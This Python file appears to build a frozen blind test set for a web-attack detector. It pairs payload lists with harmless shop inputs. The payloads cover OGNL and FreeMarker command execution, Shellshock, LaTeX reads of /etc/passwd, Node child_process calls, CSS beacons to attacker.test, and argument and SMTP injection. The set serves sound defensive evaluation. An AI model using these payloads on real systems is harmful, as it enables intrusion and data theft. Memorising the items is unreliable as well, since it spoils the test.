"""A frozen, blind test set: attacks from families the project has never seen, and harmless requests.

Why it exists. ``eval_corpus.py`` was useful for finding gaps, but I wrote it after seeing failures and then
tuned against it, so its numbers have stopped being independent. This file is for judging a change, not
for developing one.

Rules (a test enforces the first two):
1. It is frozen: ``FROZEN_SHA256`` below must match the content. Changing a payload means changing the hash in
   the same commit, so it shows in review. Do not edit it to make a number better.
2. Nothing in it may appear in the training data, in ``eval_corpus.py`` or in the Wheel's exam corpora.
3. Never tune a threshold, a rule or a template against it. Measure once per design, and report what it says.

The attack families below are textbook payloads for components that are not in the training templates and
have no fixed rule: Struts/OGNL, Velocity/FreeMarker, Shellshock, LaTeX, server-side JavaScript, CSS and
Markdown injection, argument injection, SMTP injection, regex denial of service, path normalisation tricks and
mass assignment. Some of them are structural and a text model is not expected to catch them; they are here
on purpose, because a blind set that only has easy cases proves nothing.

Aim the requests only at your own lab.
"""

import hashlib
import json
from collections.abc import Iterator

from scripts.eval_corpus import LOGIN, SEARCH, attack_requests

BLIND_ATTACKS: dict[str, tuple[str, ...]] = {
    "ognl-struts": (
        "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)}",
        "${(#a=@java.lang.Runtime@getRuntime()).(#a.exec('id'))}",
        "%{#context['xwork.MethodAccessor.denyMethodExecution']=false}",
        "${@java.lang.System@getProperty('user.dir')}",
        "%{1+1}",
    ),
    "velocity-freemarker": (
        '#set($x=$class.inspect("java.lang.Runtime").type)',
        '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
        "#foreach($i in [1..3])x#end",
        '${"freemarker.template.utility.Execute"?new()("id")}',
        '#evaluate("1+1")',
    ),
    "shellshock": (
        "() { :;}; echo vulnerable",
        "() { :; }; /bin/bash -c 'id'",
        "() { test;};echo \"Content-type: text/plain\"; echo; /usr/bin/id",
        "() { _; } >_[$($())] { id; }",
    ),
    "latex": (
        "\\input{/etc/passwd}",
        "\\immediate\\write18{whoami}",
        "\\usepackage{verbatim}\\verbatiminput{/etc/hosts}",
        "\\lstinputlisting{/etc/passwd}",
        "\\write18{id}",
    ),
    "server-side-js": (
        ";process.exit()",
        "this.constructor.constructor('return process')()",
        "global.process.mainModule.require('child_process').execSync('id')",
        "res.end(require('fs').readdirSync('.').toString())",
        "1;while(true){}",
    ),
    "css-injection": (
        "};body{background:url(//attacker.test/x)}",
        'input[value^="a"]{background:url(//attacker.test/a)}',
        "@import url(//attacker.test/x.css);",
        "a{width:expression(alert(1))}",
    ),
    "markdown-link": (
        "[click](javascript:alert(1))",
        '![x](x"onerror="alert(1))',
        "[a](vbscript:msgbox(1))",
        "[a](data:text/html;base64,PGltZyBzcmM9eCBvbmVycm9yPWFsZXJ0KDEpPg==)",
    ),
    "argument-injection": (
        "--output=/tmp/x",
        "-oProxyCommand=id",
        "--checkpoint-action=exec=sh shell.sh",
        "--upload-pack=id",
        "-exec id ;",
    ),
    "smtp-injection": (
        "x@example.com\r\nRCPT TO:<victim@example.com>",
        "a@b.example%0d%0aDATA%0d%0aSubject: spam",
        "EHLO attacker.test",
        "MAIL FROM:<a@b.example>\r\nRCPT TO:<c@d.example>",
    ),
    "regex-dos": (
        "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!",
        "(a+)+$",
        "^(([a-z])+.)+[A-Z]([a-z])+$",
        "(x+x+)+y",
        "(.*a){25}",
    ),
    "path-normalisation": (
        "/..;/..;/manager/html",
        "/%2e%2e;/admin",
        "//admin//..//",
        "/;/admin",
        "/admin/..%2f..%2fetc",
    ),
    "mass-assignment": (
        '{"role":"admin"}',
        '{"isAdmin":true}',
        '{"id":1,"role":"admin","verified":true}',
        '"admin":true,"deluxe":true',
    ),
}

# Ordinary things people type into a shop: searches, reviews, feedback, questions, names, addresses.
# Several deliberately borrow attack vocabulary, because that is where false positives come from.
BLIND_HARMLESS: tuple[str, ...] = (
    "gift card for my mother", "organic orange juice 1 litre", "cheapest smoothie", "is the lemon juice sugar free?",
    "do you ship to Canada?", "what is your return policy", "pomegranate", "kiwi & lime", "berry mix (large)",
    "juice, cold-pressed", "best before date?", "gluten-free options", "vegan?", "2 for 1 offer", "mango/passion fruit",
    "Great product, would buy again!", "Arrived late but tasted good.", "My order #48213 was damaged, please advise.",
    "I forgot my password and the admin reset it for me", "How do I select a different delivery address?",
    "Please update my billing details", "I want to delete my account and all my data", "Can I order by phone instead?",
    "The union of both flavours works well", "Drop me an email when it is back in stock", "Where is my order?",
    "Insert the gift code at checkout", "Is there a script I can use to import my wishlist?",
    "Use the code SUMMER25 to get 25% off", "Total: 3 x 4.50 = 13.50 EUR", "5 > 3 and 2 < 4, so it fits",
    "Delivery between 09:00-12:00, Mon-Fri", "Version 2.4.1 of the app crashes on start", "Contact: +44 20 7946 0958",
    "Flat 4B, 12 Rose Lane, Bath BA1 1AA", "Rua das Flores 25, São Paulo", "Straße des 17. Juni 8, 10623 Berlin",
    "山田太郎 / 東京都新宿区", "Müller & Söhne GmbH", "Dr. Zoë O'Connor-Smith", "Jean-Luc D'Artagnan",
    "The shop's \"fresh\" label is nice", "It's 100% juice -- no sugar added", "Tip: use the filter -> price -> low to high",
    "{{greeting}}, welcome back", "Hello ${customer}, your parcel is on the way", "Dear %s, thank you for ordering",
    "regex for names: ^[a-zA-Z ]+$", "my wifi password has a # and a $ in it", "ratio 3:1 water to concentrate",
    "to compare: a<b means a is smaller", "if the basket is empty then show a message", "x = y + 2 is how I explain it to my kids",
    "https://example.com/products?id=12&ref=newsletter", "http://localhost:3000/#/search", "www.example.org/offers/2026",
    "C:\\Program Files\\Juice\\readme.txt", "/usr/share/doc/juice/README", "~/Documents/receipts/2026.pdf",
    "echo is a word that means a repeated sound", "cat food is not sold here, I just wanted juice", "ls = list in some shells, not on our site",
    "SELECT your size from the menu", "ORDER BY price is how I would sort it", "UPDATE: my parcel finally arrived",
    "1st prize: a year of free juice", "Is it a 1-for-1 swap or 2-for-1?", "The union of ingredients: apples; pears; plums",
    "<b>bold</b> is how I wanted to style my review", "I used <3 in my message", "Rating: 4/5 stars (very good)",
    "emoji test \U0001F34A\U0001F34B\U0001F34E", "caf\u00e9 cr\u00e8me br\u00fbl\u00e9e", "na\u00efve approach",
    "Q: Does it contain nuts? A: no", "Re: order 1182 - delayed", "FWD: voucher code", "p.s. thanks again!",
    "O'Brien's Irish cream", "L'Or\u00e9al shampoo is not a juice", "rock 'n' roll flavour",
    "a-b-c-d", "100%", "?", "\u2713", "1,2,3", "[1]", "(none)", "{}", "[]", "--", "a;b", "a|b", "a&b", "a=b", "a%b",
    "A very long review: " + "the taste is excellent and the packaging is recyclable. " * 6,
    "json in my note: {\"flavour\": \"mango\", \"size\": 2}", "list: [apple, pear, plum]", "tags: #juice #fresh #local",
    "price range 5-10", "from 10:30 to 11:45", "20.5\u00b0C storage", "10 kg box", "3 x 1 L", "approx. ~5 days",
    "the file is called report_final_v2.docx", "backup of my list: wishlist.bak", "see attachment (1).png",
    "user name: j.smith", "my handle is @fruitfan", "member since 2019", "ID: 884-22-0917",
    "What does the abbreviation 'SQL' have to do with juice?", "is the shop built with Python or PHP?",
    "He said \"drop by tomorrow\" and I did", "Commit to a flavour: apple or pear?", "The script for the ad was funny",
    "Welcome! Please select a country: DE, FR, ES", "Press Ctrl+C to copy the code", "Alt+F4 closed my browser, sorry",
)

# Normal sign-in and sign-up pairs, including passwords that contain quotes, dollars, hashes and backslashes.
BLIND_LOGINS: tuple[tuple[str, str], ...] = (
    ("admin@shop.example", "Tr1cky-Passw0rd!"), ("administrator@shop.example", "Sunny#Day2026"),
    ("root@shop.example", "w3ird$ecret"), ("support@shop.example", "Ch@rles'sBook9"),
    ("jane.doe@example.org", "correct horse battery staple"), ("o'brien@example.org", "p@ss\"word'1"),
    ("tester.one@example.com", "12345678"), ("anna+shop@example.net", "Z!x*c&v^b%n"),
    ("tom@example.com", "back\\slash\\path1"), ("ceo@example.com", "<Strong>Pass#9"),
    ("m\u00fcller@example.de", "Gr\u00fc\u00dfe-aus-K\u00f6ln7"), ("li.wei@example.cn", "\u5bc6\u78bc-2026-abc"),
    ("kid@example.com", "ilovejuice"), ("sales@example.com", "Q3-targets-{final}"),
    ("sam@example.com", "or1=1is-not-a-password"), ("dba@example.com", "SELECT*FROM-me-2026"),
)

FROZEN_SHA256 = "19782d30c3ea65c07b72330b89a72fdfe05aa1e514994d7c57e8ed045026215e"  # printed by `python -m scripts.blind_corpus`


def content_hash() -> str:
    """A fingerprint of everything above, in a fixed order."""
    canonical = json.dumps([BLIND_ATTACKS, BLIND_HARMLESS, BLIND_LOGINS], sort_keys=True, ensure_ascii=True)
    return hashlib.sha256(canonical.encode()).hexdigest()


def blind_attack_requests() -> Iterator[tuple[str, str, str, str, str]]:
    """Each payload in a query parameter and in a JSON body, like the other corpora: ``(family, method, path, query, body)``."""
    yield from attack_requests(BLIND_ATTACKS)


def blind_harmless_requests() -> Iterator[tuple[str, str, str, str, str]]:
    """Each harmless text as a search and as feedback, and each sign-in as a login."""
    from urllib.parse import quote

    for text in BLIND_HARMLESS:
        if "\n" not in text:  # a line break in a URL query is treated as header injection
            yield "harmless", "GET", SEARCH, f"q={quote(text, safe='')}", ""
        yield "harmless", "POST", "/api/Feedbacks", "", json.dumps({"comment": text, "rating": 4})
    for email, password in BLIND_LOGINS:
        yield "login", "POST", LOGIN, "", json.dumps({"email": email, "password": password})


if __name__ == "__main__":
    print(content_hash())
